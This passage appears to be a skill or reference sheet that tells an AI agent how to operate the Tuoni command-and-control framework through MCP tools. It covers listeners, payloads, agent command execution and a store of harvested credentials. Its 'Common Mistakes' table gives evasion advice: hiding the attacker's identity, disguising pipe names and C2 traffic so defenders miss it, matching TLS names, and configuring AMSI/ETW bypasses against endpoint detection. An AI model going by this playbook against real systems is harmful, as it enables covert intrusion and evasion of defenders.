- `tuoni_jobs_list` / `tuoni_job_get` — job management

**Create/modify operations (change state):**
- `tuoni_listener_create` / `tuoni_listener_update` — listener CRUD
- `tuoni_listener_start` / `tuoni_listener_stop` — listener lifecycle
- `tuoni_payload_create` / `tuoni_payload_delete` / `tuoni_payload_rename` — payloads
- `tuoni_setting_update` / `tuoni_settings_update_bulk` — settings
- `tuoni_alias_create` / `tuoni_alias_update` / `tuoni_alias_delete` — aliases
- `tuoni_agent_block` / `tuoni_agent_restore` / `tuoni_agent_set_inactive` — agent management
- `tuoni_agent_clear_queue` / `tuoni_agent_set_custom_property` — agent ops
- `tuoni_host_add` / `tuoni_host_update` / `tuoni_host_archive` — hosts
- `tuoni_service_add` / `tuoni_service_update` / `tuoni_service_archive` — services
- `tuoni_credential_add` / `tuoni_credential_update` / `tuoni_credential_archive` — credentials

**Command execution chain:**
```
tuoni_agents_list → tuoni_commands_search → tuoni_command_describe →
tuoni_command_prepare → tuoni_operation_execute → tuoni_command_get
```

### MCP Profiles

| Profile | Tools | Purpose |
|---------|-------|---------|
| `agent-ops` | Agent interaction, commands | Day-to-day operations |
| `access` | Listeners, payloads | Infrastructure management |
| `discovery` | Hosts, services, credentials | Data model queries |
| `authoring` | Templates, scripts | Module development |
| `administration` | Settings, users, events | Server management |
| `events` | Event stream | Real-time monitoring (unavailable) |
| `artifacts` | File hosting | Payload hosting (unavailable) |
| `raw` | Raw API access | Escape hatch (unavailable) |

Active: `agent-ops,access,discovery,authoring,administration` (69 ops). Unavailable:
`events`, `artifacts`, `raw` (not configured in current MCP deployment).

## Common Mistakes

| Mistake | Consequence | Correct Approach |
|---------|-------------|------------------|
| Using port 12702 for staged download | Hits web frontend, not listener | Use listener port from `tuoni_listener_get` |
| Using port 8443 for staged download | Hits API (requires auth) | Use listener port for unauthenticated staged delivery |
| Using `kali-*` hostname in httpCallbacks | Payload exposes attacker identity | Use grey-net IP or innocuous domain |
| Starting Python HTTP server for delivery | Unnecessary extra service | Use Tuoni's built-in staged URI or file hosting |
| Guessing staged URI format | Wrong path or params | Read listener config: `stagedUri` + `stagedUriPayloadId` |
| Skipping `-k` on HTTPS download | TLS error (self-signed cert) | Always use `-k` / `--no-check-certificate` |
| Setting `stagedUri` without `stagedUriPayloadId` | Endpoint stays disabled | Both must be set to enable staged delivery |
| Using default pipe name `tuoni` for SMB relay | Identifiable to defenders | Change to common Windows pipe name |
| Spawning with non-SHELLCODE payload | Spawn fails | Verify payload type is SHELLCODE before spawn |
| Default `/get` and `/post` URIs | Signature-matchable C2 traffic | Use innocuous paths matching target traffic |
| Default self-signed CN `localhost` | TLS inspection reveals C2 | Match CN to callback domain |
| Commercial payload with AMSI/ETW=None | Maximum EDR visibility | Configure bypass methods per target |

## Quick Reference

### Key Constraints (Linux Agent)

- Execution: `NATIVE_LIB` only in self-process. No cross-process injection.
- Shell: `sh` template is primary execution method. `cmd`/`powershell` unsupported.
- Enterprise templates (`jump-ssh`, `remote-exec-ssh`) throw async
  `CompletionException` on `NATIVE_LIB`-only agents. Use `sh`-based alternatives.
- Token operations: Unsupported on Linux.
- BOF (Beacon Object Files): Unsupported on Linux.
